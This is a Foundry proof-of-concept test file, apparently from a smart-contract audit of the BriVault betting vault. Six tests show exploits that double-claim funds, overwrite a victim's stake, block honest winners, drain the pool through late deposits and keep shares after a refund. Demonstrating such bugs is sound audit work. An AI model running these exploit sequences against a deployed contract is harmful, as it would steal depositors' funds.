// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;
import {Test, console} from "forge-std/Test.sol";
import {BriVault} from "../src/briVault.sol";
import {IERC20} from "@openzeppelin/contracts/token/ERC20/IERC20.sol";
import {MockERC20} from "./MockErc20.t.sol";

contract Poc is Test {
    BriVault v; MockERC20 t;
    address owner = makeAddr("owner");
    address u1 = makeAddr("u1"); address u2 = makeAddr("u2");
    address A = makeAddr("A"); address B = makeAddr("B");
    uint256 start; uint256 end_;
    string[48] c;

    function setUp() public {
        start = block.timestamp + 2 days; end_ = start + 31 days;
        t = new MockERC20("M","M");
        address[5] memory us = [u1,u2,A,B,owner];
        for (uint i; i<5; i++) { t.mint(us[i], 100 ether); }
        vm.prank(owner);
        v = new BriVault(IERC20(address(t)), 150, start, makeAddr("fee"), 0.0002 ether, end_);
        for (uint i; i<48; i++) c[i] = string(abi.encodePacked("T", vm.toString(i)));
        vm.prank(owner); v.setCountry(c);
        address[4] memory ap = [u1,u2,A,B];
        for (uint i; i<4; i++) { vm.prank(ap[i]); t.approve(address(v), type(uint256).max); }
    }
    function dep(address who, uint256 amt) internal { vm.prank(who); v.deposit(amt, who); }

    // R1: deposit stake->receiver, shares->msg.sender
    function test_R1_double_claim() public {
        dep(u1, 10 ether);
        uint256 a0 = t.balanceOf(A); uint256 b0 = t.balanceOf(B);
        vm.prank(A); v.deposit(5 ether, B);
        vm.prank(B); v.cancelParticipation();            // B refunded, burns 0 shares
        uint256 sh = v.balanceOf(A);
        vm.prank(A); v.redeem(sh, A, A);                 // needs R3 hole
        int256 profit = int256(t.balanceOf(A)+t.balanceOf(B)) - int256(a0+b0);
        console.log("R1 attacker net profit (wei):"); console.logInt(profit);
        assertGt(profit, 0);
    }
    // R2: second deposit overwrites stakedAsset
    function test_R2_overwrite() public {
        uint256 b0 = t.balanceOf(u1);
        dep(u1, 5 ether); dep(u1, 5 ether);
        vm.prank(u1); v.cancelParticipation();
        uint256 lost = b0 - t.balanceOf(u1);
        console.log("R2 user total cost incl 1.5% fees:", lost);
        // fees on 10 = 0.15; fair refund = 9.85 -> loss of principal beyond fees:
        assertEq(t.balanceOf(u1), b0 - 10 ether + 4.925 ether);
    }
    // M2: third party overwrites victim stake
    function test_M2_third_party_overwrite() public {
        uint256 b0 = t.balanceOf(u1);
        dep(u1, 10 ether);
        vm.prank(A); v.deposit(0.0003 ether, u1);
        vm.prank(u1); v.cancelParticipation();
        console.log("M2 victim got back:", t.balanceOf(u1) - (b0 - 10 ether));
        assertLt(t.balanceOf(u1), b0 - 1 ether);
    }
    // R3: loser redeems, winner cannot withdraw
    function test_R3_redeem_bypass() public {
        dep(u1, 5 ether); dep(u2, 5 ether);
        vm.prank(u1); v.joinEvent(0);
        vm.prank(u2); v.joinEvent(1);
        vm.warp(end_ + 1);
        vm.prank(owner); v.setWinner(0);
        uint256 s2 = v.balanceOf(u2);
        vm.prank(u2); v.redeem(s2, u2, u2);
        console.log("R3 loser got back:", t.balanceOf(u2) - 95 ether);
        vm.prank(u1);
        vm.expectRevert();
        v.withdraw();
    }
    // H3: deposit after join => payout > entitlement, pool insolvent
    function test_H3_deposit_after_join() public {
        dep(u1, 5 ether); vm.prank(u1); v.joinEvent(0);
        dep(u2, 5 ether); vm.prank(u2); v.joinEvent(1);
        dep(A, 5 ether); vm.prank(A); v.joinEvent(0);
        dep(A, 1 ether);                                  // after join, not recorded
        vm.warp(end_ + 1);
        vm.prank(owner); v.setWinner(0);
        uint256 a0 = t.balanceOf(A);
        vm.prank(A); v.withdraw();
        console.log("H3 attacker payout:", t.balanceOf(A)-a0);
        vm.prank(u1);
        vm.expectRevert();
        v.withdraw();                                     // honest winner now reverts
    }
    // H2: transfer shares then cancel => refund + keep shares
    function test_H2_transfer_then_cancel() public {
        dep(u1, 10 ether);
        dep(A, 5 ether);
        uint256 a0 = t.balanceOf(A);
        uint256 sh = v.balanceOf(A);
        vm.prank(A); v.transfer(B, sh);
        vm.prank(A); v.cancelParticipation();            // refund, burns 0
        vm.prank(B); v.redeem(sh, B, B);
        console.log("H2 A refund + B redeem:", (t.balanceOf(A)-a0) + t.balanceOf(B) - 100 ether);
        assertGt((t.balanceOf(A)-a0) + (t.balanceOf(B)-100 ether), 4.925 ether);
    }
}
